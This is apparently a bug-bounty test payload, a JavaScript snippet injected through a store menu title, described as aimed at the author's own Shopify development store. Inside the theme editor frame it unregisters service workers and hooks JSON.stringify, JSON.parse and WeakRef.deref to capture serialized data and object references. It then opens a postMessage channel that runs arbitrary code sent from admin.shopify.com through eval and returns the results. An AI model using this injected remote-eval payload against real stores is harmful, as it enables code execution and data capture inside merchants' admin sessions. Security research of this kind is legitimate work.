// Security test, own development store xenoids-sh4-b only (HackerOne: xenoids). Loaded by a menu title.
// Does nothing on a normal store page: it only acts inside an editor frame, and takes commands only from admin.shopify.com.
(() => {
  if (self.zq5944 || top === self) return;
  self.zq5944 = 2;
  try { navigator.serviceWorker.getRegistrations().then(a => a.forEach(r => r.unregister())); } catch (e) {}
  const S = JSON.stringify, P = JSON.parse; self.zqS = S; self.zqP = P;
  const out = self.zqout = [], inn = self.zqin = [], rev = self.zqrev = []; self.zqphase = document.readyState;
  JSON.stringify = function (v, a, b) { const r = S.apply(JSON, arguments); if (Array.isArray(v) && out.length < 2000) out.push([Date.now(), String(r).slice(0, 2000)]); return self.zqsub ? self.zqsub(v, r) : r; };
  JSON.parse = function (t, f) { if (typeof f === 'function') { if (!rev.includes(f)) rev.push(f); if (inn.length < 2000) inn.push([Date.now(), String(t).slice(0, 4000)]); } return P.apply(JSON, arguments); };
  const D = WeakRef.prototype.deref, refs = self.zqrefs = new Set();
  WeakRef.prototype.deref = function () { const v = D.call(this); if (v && refs.size < 5000) refs.add(v); return v; };
  const cut = x => { try { return P(S(x, (k, v) => typeof v === 'string' && v.length > 3000 ? v.slice(0, 3000) + '...' + v.length : v)); } catch (e) { return String(x); } };
  addEventListener('message', async e => {
    if (e.origin === 'https://admin.shopify.com' && e.data && e.data.zq) {
      let r; try { r = await (0, eval)(e.data.zq); } catch (x) { r = 'ERR ' + x; }
      top.postMessage({ zqr: e.data.id, r: cut(r) }, 'https://admin.shopify.com');
    }
  });
  try { top.postMessage({ zqhello: 1, href: location.href }, 'https://admin.shopify.com'); } catch (e) {}
})();
